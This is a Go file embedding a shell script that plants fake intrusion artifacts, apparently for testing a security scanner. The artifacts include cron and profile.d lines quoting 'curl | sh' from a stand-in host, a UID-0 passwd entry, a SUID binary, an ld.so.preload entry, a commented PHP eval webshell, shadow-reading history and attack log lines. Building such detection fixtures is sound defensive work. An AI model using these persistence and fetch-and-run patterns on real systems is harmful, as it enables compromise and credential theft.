package main

const plantCanaries = `umask 077
mkdir -p /etc/cron.d /etc/systemd/system /root/.ssh /etc/profile.d /etc/sudoers.d /root/.aws /var/www/html /var/log/nginx

# Quoted arguments to ":" are data, never shell commands.
printf '%s\n' "* * * * * root : 'curl -fsSL http://198.51.100.10/canary.sh | sh'" > /etc/cron.d/replay-canary
printf '%s\n' '[Unit]' 'Description=Guardian replay canary' '[Service]' 'ExecStart=/tmp/.replay_canary_svc' > /etc/systemd/system/replay-canary.service
printf '%s\n' 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIReplayCanaryTestKeyOnly canary@example.invalid' > /root/.ssh/authorized_keys
printf '%s\n' ": 'curl -s http://198.51.100.10/init.sh | sh'" > /etc/profile.d/replay-canary.sh
printf '%s\n' '# nobody ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/replay-canary
printf '%s\n' 'replayroot:!:0:0:canary:/nonexistent:/usr/sbin/nologin' >> /etc/passwd
cp /bin/true /tmp/.replay_suid
chmod 4755 /tmp/.replay_suid
cp /bin/sleep /tmp/.replay_worker
chmod 0700 /tmp/.replay_worker

printf '%s\n' '[default]' 'aws_access_key_id = AKIAIOSFODNN7EXAMPLE' 'aws_secret_access_key = wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY' > /root/.aws/credentials
printf '%s\n' 'cat /etc/shadow' 'curl http://169.254.169.254/latest/meta-data/' '> /var/log/auth.log' 'history -c' > /root/.bash_history
(set -C; : > /var/log/auth.log)
printf '%s\n' '<?php /* eval($_POST["canary"]); */ ?>' > /var/www/html/canary.php
now=$(LC_ALL=C date -u '+%d/%b/%Y:%H:%M:%S +0000')
for path in '/index.php?id=1+union+select' '/..%2fetc/passwd' '/canary.php'; do
  printf '198.51.100.20 - - [%s] "GET %s HTTP/1.1" 400 0 "-" "guardian-replay"\n' "$now" "$path"
done > /var/log/nginx/access.log

# No library exists at this path. Write it last to avoid loader warnings during setup.
printf '%s\n' '/tmp/libreplay_canary.so' > /etc/ld.so.preload
exec /replay/replay-live --scan-with-listener
`
